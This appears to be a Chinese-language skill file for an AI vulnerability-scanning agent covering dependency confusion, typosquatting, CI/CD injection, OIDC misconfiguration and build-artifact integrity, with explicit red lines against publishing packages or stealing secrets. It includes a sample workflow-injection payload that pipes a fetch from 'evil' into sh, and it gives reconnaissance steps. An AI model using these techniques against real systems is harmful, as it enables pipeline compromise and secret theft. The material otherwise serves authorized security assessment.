---
name: supply-chain-dependency-confusion
description: 供应链与依赖混淆攻击面。npm/PyPI/NuGet/Maven/Go module 的私有包命名空间接管（dependency confusion）、typosquat 与 brand-jacking、私有 registry 配置错误（.npmrc/.pip.conf/settings.xml/NuGet.config 的 extra-index 优先级）、CI 构建时的环境变量与 token 泄露、GitHub Actions 的 pull_request_target 与 workflow 注入、OIDC 联邦信任滥用、构建产物投毒与 CDN 前插、SBOM 与 lockfile 完整性校验缺失。含"绝不向公共 registry 发布真实包"的红线
whenToUse: 目标有自研 SDK/私有 npm 包/PyPI 内部包；发现 .npmrc/.pip.conf/NuGet.config/Maven settings 泄露；需要评估 CI/CD 供应链完整性、构建产物可篡改性
role: vuln-scan
enabled: true
---

# 供应链 / 依赖混淆

## 0. 红线

- **绝不向公共 registry 发布**任何与目标私有包同名或相似的包（哪怕只是为了"证明可接管"）。这会真实影响全球开发者，是明确的越界。
- 证明"可接管"的合法方式：**在目标自己的 registry 上**创建一个同名占位包、或在我方私有 registry 演示解析顺序差异。
- 不投毒、不植入后门、不窃取凭据。

## 1. 依赖混淆（Dependency Confusion）原理

私有包 `@corp/utils` 在企业私有 registry；若构建配置允许"找不到就去公共源拿"，攻击者在公共 npm 注册 `@corp/utils` 更高版本 → 构建时 `npm install` 拉到公共版本 → 代码执行。

**成立需要三个条件同时满足**：
1. 私有 scope/包名在公共 registry **未被占用**
2. 客户端配置允许 fallback 到公共源（或 scope 未 pin 到私有 registry）
3. 公共版本号 **高于**私有版本（或 lockfile 缺失/被忽略）

## 2. 各生态的配置坑

### npm / yarn / pnpm
```ini
# 危险：scope 未 pin，且 registry 是全局的
registry=https://registry.npmjs.org/
@corp:registry=https://registry.npmjs.org/     ← 错：私有 scope 指向公共

# 安全：私有 scope 明确 pin
@corp:registry=https://npm.corp.internal/
registry=https://registry.npmjs.org/
```
`.yarnrc.yml` 的 `npmScopes` 同理。**关键判据**：`npm config get @corp:registry` 是否等于公共源。

### PyPI / pip
```ini
# 危险：extra-index-url 会与主源**合并**（不是优先级），同名包谁版本高用谁
[global]
index-url = https://pypi.org/simple
extra-index-url = https://pypi.corp.internal/simple   ← 这个方向是远的，反而更危险
```
正确写法是用 `--index-url`（唯一源）或私有源在前 + 严格的 `find-links`/hash pinning。
**判据**：`pip config list` 里有 `extra-index-url` → 存在混淆面。

### NuGet
```xml
<!-- 危险：多个 source 无顺序保证 -->
<packageSources>
  <add key="corp" value="https://nuget.corp.internal/v3/index.json" />
  <add key="nuget.org" value="https://api.nuget.org/v3/index.json" />
</packageSources>
```
NuGet 用 `<packageSourceMapping>` 才能强制按前缀路由。

### Maven / Gradle
`settings.xml` 的多个 `<repository>` 会被依次尝试；`repositories` 里若含 `maven-central` 且私有包坐标与中央仓库的 groupId 重合 → 混淆。
Gradle 的 `dependencyResolutionManagement.repositoriesMode = FAIL_ON_PROJECT_REPOS` 可强制集中管理。

### Go module
`GOPRIVATE` / `GONOSUMDB` / `GONOSUMCHECK` 配置缺失 → 私有模块名若与公共路径重合（如 `github.com/corp/x` 未在 corp 的 GitHub org 下创建）→ **任何人可创建该 repo**。
判据：`go env GOPRIVATE` 是否覆盖私有模块前缀。

## 3. 侦察：怎么发现目标用了什么私有包

| 来源 | 提取什么 |
|---|---|
| 前端 bundle 的 `sourceMappingURL` / 注释 | 内部包名、构建工具版本 |
| 泄露的 `.npmrc` / `.pip.conf` / `settings.xml` / `NuGet.config` | registry 地址、scope、token |
| `.github/workflows/*.yml`（若仓库公开或被泄露） | `npm ci` / `pip install` 命令、secrets 名 |
| Docker 镜像层（`docker history`/`dive`） | `package.json`/`requirements.txt`/`go.mod` |
| CI 日志泄露（Jenkins/GitLab 公开构建页） | 完整依赖列表 + registry URL |
| SBOM（`/sbom.json`、`/.well-known/sbom`） | 全量依赖树 |
| 招聘 JD / 技术博客 | 技术栈与自研包名 |

**判据**：拿到包名后，在公共 registry 查是否已存在：
```
https://registry.npmjs.org/@corp%2Futils      → 200 = 已被占用（无混淆面）；404 = 可被抢注
https://pypi.org/pypi/corp-utils/json          → 404 = 可抢注
```

## 4. Typosquat / brand-jacking

- 与热门包差一个字符（`reqeusts` vs `requests`）、换连字符（`lodash-utils` vs `lodash.utils`）、加后缀（`-cli`/`-sdk`）。
- 判据：**目标项目里是否真的引用了这个错名**（在 lockfile 里搜）。只是"存在这样的包"不是目标的问题。
- 报告口径：只能报"目标 lockfile 引用了 typosquat 包 X（正版是 Y），该包作者可控/内容可疑"。

## 5. CI/CD 注入面

### GitHub Actions
| 模式 | 风险 |
|---|---|
| `on: pull_request_target` + checkout PR 代码 | **PR 里的代码在 base 上下文执行，可读 secrets** |
| `${{ github.event.issue.title }}` 直接插进 `run:` | 脚本注入（title 里放 `"; curl evil|sh"`） |
| `actions/checkout` 未 pin commit（用 `@v3`） | tag 可被移动 → 上游投毒 |
| 自托管 runner + 公共仓库 PR | PR 可跑到内网 runner |
| `workflow_run` 下游 workflow 信任上游 artifact | artifact 可被替换 |

判据：能在 PR 里改一个文件让 CI 打印 `env` 或把 secret POST 出去 → 成立。**只读 `env` 里的非敏感项证明可达，不要真的外带 secret**。

### GitLab CI
- `.gitlab-ci.yml` 里 `script:` 拼接用户可控变量 → 命令注入。
- `include: remote:` 指向可控 URL → 远程代码执行。
- Protected branch / protected variable 配置缺失 → MR 分支能读生产 secret。

### Jenkins
- `/script` Groovy 控制台（需 admin）/ `/scriptApproval`。
- 未授权的 `/job/<name>/build`（带参数）→ 可注入 shell（若 job 用参数拼命令）。
- 凭据绑定 `withCredentials` + PR 触发 → 可读凭据。

### OIDC 联邦
GitHub/GitLab 的 OIDC → AWS/GCP/Azure 的 `AssumeRoleWithWebIdentity`。
**常见错配**：trust policy 的 `sub` 条件写成 `repo:corp/*`（任意分支/任意 PR）而不是 `repo:corp/repo:ref:refs/heads/main` → 任何能开 PR 的人都能拿云凭据。
判据：`sub` 条件里是否有 `pull_request` 或通配；能否在 PR 里跑 `aws sts get-caller-identity` 成功。

## 6. 构建产物投毒（不需要碰 CI）

- 静态站点/前端产物若从第三方 CDN 加载且**无 SRI**（`integrity=` 属性）→ 第三方被入侵即等于目标被入侵。这是**目标侧的真实缺陷**（缺 SRI），可直接报。
- 自托管 CDN 的 `Last-Modified` / `ETag` 与内容不符 → 可能被前插。取证法：比对两次拉取的 sha256 + 检查是否有非预期的 `<script src>`。
- 判据：`curl -s https://target/app.js | sha256sum` 与官方发布 hash 不一致，或文件里出现未知域名加载 → 成立。

## 7. lockfile / SBOM 完整性

- 无 lockfile（只有 `package.json`）→ 每次构建解析最新版本 → 上游被投毒即中招。
- lockfile 里 `resolved` 指向非官方 registry → 供应链已被改向。
- `npm ci` vs `npm install`：前者严格按 lockfile，后者可能升级。
- 判据：`grep -c 'resolved.*registry.npmjs.org' package-lock.json` 与总条目数的比值；出现 `http://`（非 https）或私有 IP → 高危。

## 8. fail-closed 判据

- 公共 registry 上包名已被**目标自己**注册 → 无混淆面（除非能劫持账号）。
- `extra-index-url` 存在但私有包名带强随机后缀（`corp-utils-8f3a2b`）→ 抢注成本极高，记"低风险"。
- CI 里能看到 `${{ secrets.X }}` 但该 workflow 只在 `push` 到 main 触发 → 无外部触发面。
- GitHub Actions 用了 `pull_request_target` 但**没有 checkout PR 代码** → 安全（这是官方推荐写法）。
- 前端加载第三方脚本有 `integrity` + `crossorigin` → SRI 到位，不是缺陷。

## 9. 工具

`npm view`/`npm search`、`pip index versions`、`nuget list`、`go list -m`、`syft`（SBOM 生成）、`grype`/`trivy`（漏洞+配置扫描）、`osv-scanner`、`dep-scan`、`trufflehog`/`gitleaks`（CI 日志/仓库密钥扫描）、`dive`（镜像层分析）、`actionlint`（workflow 静态检查）。
